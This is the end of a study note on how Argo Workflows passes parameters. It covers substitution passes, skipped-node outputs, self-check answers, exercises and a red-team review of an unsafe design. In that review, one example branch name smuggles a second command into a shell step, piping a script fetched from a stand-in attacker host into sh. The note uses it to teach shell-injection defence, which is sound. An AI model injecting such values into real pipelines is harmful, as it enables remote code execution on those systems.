| Anything large or binary | Artifact ([[05 - Artifacts and Artifact Repositories]]) | Parameters live in the Workflow object, which has a size limit |
| A value later steps and the exit handler all need | `globalName` | One name, readable everywhere, shown on the workflow |
| A small computation (truncate, choose, cast) | `{{=...}}` with expr and Sprig | No extra pod |
| A real transformation of data | A script step or a data template | Testable code, not a one-liner |
| A human decision mid-run | Suspend template with `supplied` | Built-in UI prompt |
| A downstream step that must work whether or not a producer ran | `valueFrom.default` on the producer, input `default`, or `??` | Required since v4.0.7 to avoid a terminal error |

## Sources

- `argo-workflows` `pkg/apis/workflow/v1alpha1/workflow_types.go` at v4.1.7: `Parameter`, `ValueFrom`, `SuppliedValueFrom`, `Parameter.HasValue`, `Parameter.GetValue`
- `argo-workflows` `pkg/apis/workflow/v1alpha1/anystring.go` at v4.1.7: `AnyString.UnmarshalJSON`
- `argo-workflows` `util/template/template.go`, `kind.go`, `simple_template.go`, `expression_template.go`, `replace.go`, `resolve_var.go`, `validate.go` at v4.1.7: `impl.replace`, `ReplaceStrict`, `isStrictTag`, `parseTag`, `simpleReplaceStrict`, `expressionReplaceStrict`, `expressionReplaceCore`, `getIdentifiers`, `IsMissingVariableErr`, `ReplaceStrictAny`, `Validate`
- `argo-workflows` `util/expr/env/env.go` at v4.1.7: `GetFuncMap`, `toJSON`, `jsonPath`, removal of Sprig `env` and `expandenv`
- `argo-workflows` `util/expand/expand.go` at v4.1.7: `Expand`, `removeConflicts`
- `argo-workflows` `util/variables/` and `util/variables/keys/` at v4.1.7: `Define`, `Key.Set`, `Key.SetSkipped`, variable declarations
- `argo-workflows` `workflow/common/util.go` at v4.1.7: `ProcessArgs`, `overwriteWithDefaultParams`, `overwriteWithArguments`, `substituteAndGetConfigMapValue`, `SubstituteParams`
- `argo-workflows` `workflow/common/configmap.go` and `common.go` at v4.1.7: `GetConfigMapValue`, `LabelKeyConfigMapType`, `LabelValueTypeConfigMapParameter`, `AbsentOptionalArgumentValue`, `GlobalVarValidWorkflowVariablePrefix`
- `argo-workflows` `workflow/controller/operator.go` at v4.1.7: `setExecWorkflow`, `setGlobalParameters`, `substituteGlobalVariables`, `updateWorkflowMetadata`, `executeTemplate`, `includeScriptOutput`, `hasOutputResultRef`, `addOutputsToGlobalScope`, `addParamToGlobalScope`, `processAggregateNodeOutputs`
- `argo-workflows` `workflow/controller/scope.go` at v4.1.7: `createScope`, `getParametersAny`, `markAbsentOptionalArgs`, `addSkippedNodeOutputsToScope`, `resolveParameter`
- `argo-workflows` `workflow/controller/steps.go` and `dag.go` at v4.1.7: `resolveReferences`, `shouldExecute`, `resolveDependencyReferences`, `buildLocalScopeFromTask`, `evaluateDependsLogic`
- `argo-workflows` `workflow/controller/controller.go` at v4.1.7: `newTypedConfigMapInformer`
- `argo-workflows` `workflow/validate/validate.go` at v4.1.7: `validateArgumentsValues`, `validateInputs`, `resolveAllVariables`
- `argo-workflows` `workflow/executor/executor.go` at v4.1.7: `SaveParameters`, `CaptureScriptResult`
- `argo-workflows` `workflow/util/util.go` at v4.1.7: `ApplySubmitOpts`, `overrideParameters`, `ReadParametersFile`
- `argo-workflows` `workflow/data/data.go` at v4.1.7: `processExpression`
- `argo-workflows` `docs/variables.md`, `docs/variable-flow/variables.md`, `docs/workflow-inputs.md`, `docs/walk-through/parameters.md`, `docs/walk-through/output-parameters.md`, `docs/conditional-artifacts-parameters.md`, `docs/intermediate-inputs.md`, `docs/enhanced-depends-logic.md`, `docs/environment-variables.md`, `docs/upgrading.md`, `docs/cli/argo_submit.md`, `docs/cli/argo_node.md` at v4.1.7
- `argo-workflows` `examples/configmaps/simple-parameters-configmap.yaml` at v4.1.7
- expr language definition: https://expr-lang.org/docs/language-definition (read 2026-11-30)
- Sprig function documentation: https://masterminds.github.io/sprig/ (read 2026-11-30)

## Key takeaways

- A parameter is always a string, and the same `Parameter` type serves as workflow argument, template input, step argument and output. Which `valueFrom` sources are legal depends on where it sits.
- Values enter through `spec.arguments` (overridable with `-p`), ConfigMaps labelled `workflows.argoproj.io/configmap-type: Parameter`, input defaults and suspend nodes; they leave through `valueFrom.path`, `outputs.result` (last 256 kB, only captured when referenced) and `globalName`.
- Simple tags are map lookups; expression tags run expr with Sprig, `toJson` and `jsonpath`. `when` uses govaluate after textual substitution.
- Substitution happens at workflow start, at each step or task, and at template processing. Unknown prefixes stay literal, missing `steps.`/`tasks.` references requeue, other unresolved tags wait for a later pass.
- The submit-time validator catches simple-tag typos but never looks inside expression tags.
- Since v4.0.7 an output of a Skipped or Omitted node is absent, not empty: handle it with a producer default, a consumer default or `??`, or the node fails terminally.
- Parameters are pasted into text: pass them to shells through environment variables.

## Common misconceptions

- **"Referencing a skipped step's output gives an empty string."** Not since v4.0.7; it fails the node unless a default or `??` handles it. Two doc pages at v4.1.7 still say otherwise.
- **"`argo lint` proves my expressions are right."** The validator skips `{{=...}}` entirely.
- **"Every `{{...}}` in a workflow is resolved or rejected."** Tags with a non-Argo prefix are left literal on purpose, and some Argo tags are left literal if they never get a value.
- **"`when` uses the same language as `{{=...}}`."** `when` is govaluate over substituted text; `{{=...}}` is expr.
- **"`outputs.result` always holds the full stdout."** Only if a parent template references it, and only the last 256 kB.
- **"Any service account can read any ConfigMap through `configMapKeyRef`."** The controller reads it, only from the workflow's namespace and only with the `Parameter` label.
- **"Parameter values are escaped, so injection is impossible."** They are escaped for JSON, not for a shell, SQL or a URL.

## Self-check questions

1. A template input has `default: a`, and the caller passes `value: b`. Which value is used, and in which function is that decided?
2. Why does `{{=inputs.parameters.short-sha}}` fail, and what is the fix?
3. A step references `{{steps.flip.outputs.result}}` but the container sees an empty result. The reference is inside the exit handler only. Why might the result not have been captured?
4. In v4.1.7, `scan` was skipped by its `when`. What does `value: "{{tasks.scan.outputs.parameters.verdict}}"` do if the consumer input has a default? If it does not?
5. Why does `{{=workflow.parameters}}` not return the JSON string of all parameters?
6. A workflow stays Running with no error and a DAG task never starts. Which kind of mistake causes this, and why does lint not catch it?
7. Which process reads a `configMapKeyRef` value, and what label must the ConfigMap carry?

> [!success]- Answers
> 1. `b`. `ProcessArgs` first copies the default into `value` (`overwriteWithDefaultParams`), then overwrites it with the caller's argument (`overwriteWithArguments`).
> 2. expr parses `short-sha` as `short - sha`. Index the map: `{{=inputs.parameters['short-sha']}}`.
> 3. Stdout is only captured when `hasOutputResultRef` finds `flip.outputs.result` in the step's parent template. A reference that lives only in the exit handler template is not in the parent steps template, so `includeScriptOutput` was false. Reference it from the parent, or write the value to an output parameter file.
> 4. With a consumer default, the argument is a pure reference to an absent output, so `markAbsentOptionalArgs` replaces it with a sentinel and `ProcessArgs` treats it as not supplied: the input default applies. Without a default, `ProcessArgs` fails the node with "argument references an absent optional".
> 5. Before evaluation, `Expand` turns dotted keys into nested maps and `removeConflicts` drops the less specific key `workflow.parameters` because `workflow.parameters.<name>` keys exist. Use `workflow.parameters.json`.
> 6. A `tasks.`/`steps.` reference that can never resolve, typically a misspelt task name inside an expression tag. The strict prefix makes the resolver requeue (`IsMissingVariableErr`) instead of failing, and the validator does not inspect expression tags.
> 7. The workflow controller, from its informer cache, in the workflow's namespace. The ConfigMap needs `workflows.argoproj.io/configmap-type: Parameter`.

## Exercises

1. Read `util/template/expression_template.go` and list every condition under which an expression tag is written back unresolved instead of failing. For each, write one example tag that would hit it.
2. Predict the `report` arguments in the example for `-p environment=prod` when the scan container exits 1 and `report` uses `depends: "scan.Succeeded || scan.Failed"`. Is `scan` Skipped, Omitted or Failed, and which absent-output rule applies, if any? Check your answer against `addSkippedNodeOutputsToScope`.
3. Rewrite the example so that `scan` publishes `verdict` with `valueFrom.default: ""` and the report uses `== ''`. Explain why the behaviour now differs from `??`.
4. Open `docs/variable-flow/variables.md` and find three variables that are not in the older `docs/variables.md` reference. For each, find its `Define` call in `util/variables/keys/` and note the phase in which it becomes available.
5. Design a parameter-passing scheme for a workflow that takes a user-supplied Git branch name and must use it in a `git checkout`, a container image tag and a URL. Show where each value is validated and how it reaches each command safely.

## What changed in your mental model?

Before: a workflow is a template, and Argo fills in the blanks before running it. After: substitution is a series of passes spread over the whole run, each with its own scope and its own rule for unresolved tags. Some values only exist after other nodes finish, so the controller waits for them; some tags are not Argo's and are left alone; some are left for later. Since v4.0.7 "a step did not run" is a distinct state with its own rules, and handling it is your job. And because values are pasted as text, every place a parameter lands needs the same care as any other untrusted input.

## Can you explain this to a teammate?

A teammate's workflow passes a pod the literal string `{{workflow.parameters.region}}`, and they think Argo is broken. In two minutes, explain which three situations leave a tag literal, how to tell which one it is from `argo get -o yaml`, and why `argo lint` did or did not catch it.

## Red-team this design

> The platform team publishes a "run any script" workflow. It takes a `script` parameter and a `branch` parameter. The template is `script: {source: "git checkout {{workflow.parameters.branch}} && {{workflow.parameters.script}}"}`. A WorkflowEventBinding submits it from Git webhooks, using `valueFrom.event: payload.ref` for `branch`. Database credentials come from `configMapKeyRef` on a ConfigMap labelled `workflows.argoproj.io/configmap-type: Parameter`, "because ConfigMaps are only readable by the controller". Downstream steps use `{{steps.optional-lint.outputs.parameters.findings}}` and rely on it being empty when lint is skipped.

What can go wrong?

> [!success]- Discussion
> - **Shell injection through `branch`:** the webhook payload controls `payload.ref`, which is pasted unescaped into a shell command. A branch named `main;curl evil.example|sh` executes in the pod. Pass values as environment variables, quote them, and validate branch names against a pattern before use.
> - **`script` as a parameter is remote code execution by design:** anyone who can submit or trigger the workflow runs arbitrary code with the workflow's service account. That may be intended for trusted users; it must not be reachable from a webhook.
> - **Credentials in a ConfigMap:** ConfigMaps are not secret. Anyone with `get configmaps` in the namespace reads them, and the value is substituted into the template and visible in the workflow's node inputs and in the pod spec. Use a Kubernetes Secret mounted or referenced with `secretKeyRef` in the container.
> - **The skipped lint output:** on v4.1.7, `{{steps.optional-lint.outputs.parameters.findings}}` from a skipped step is absent, not empty. With no consumer default it fails the node terminally. Declare `valueFrom.default: ""` on the producer's output, a `default` on the consumer input, or use `??` in an expression.
> - **No enum or pattern on inputs:** nothing constrains `branch`, so even honest mistakes (spaces, slashes) change the meaning of the command and of any `when` built from it.

## Common interview and system-design question

*"How would you pass data between the steps of a container-native pipeline, and what goes wrong at scale?"* A strong answer separates small values from bulk data: small strings as parameters stored in the workflow's status, large files as artifacts in object storage. It explains how outputs are produced (files read after the container exits, stdout capture with a size cap), how they are referenced (`steps.X.outputs...`), how fan-out results are aggregated into JSON lists, and that the workflow object's size limits large parameters. Strong candidates mention the lifecycle of substitution (some values only exist later), what happens when a producer is skipped, the difference between linted simple tags and unlinted expressions, and that parameters are untrusted text that must never be pasted into a shell.

## What to build next

Take the example workflow and add a second producer that is Omitted by a `depends` condition, then make every consumer handle it with a different one of the three mechanisms. Then read [[05 - Artifacts and Artifact Repositories]], which carries the same ideas over to files: inputs and outputs, references between steps, `globalName`, and what happens when an optional output is missing.

**Next:** [[05 - Artifacts and Artifact Repositories]]
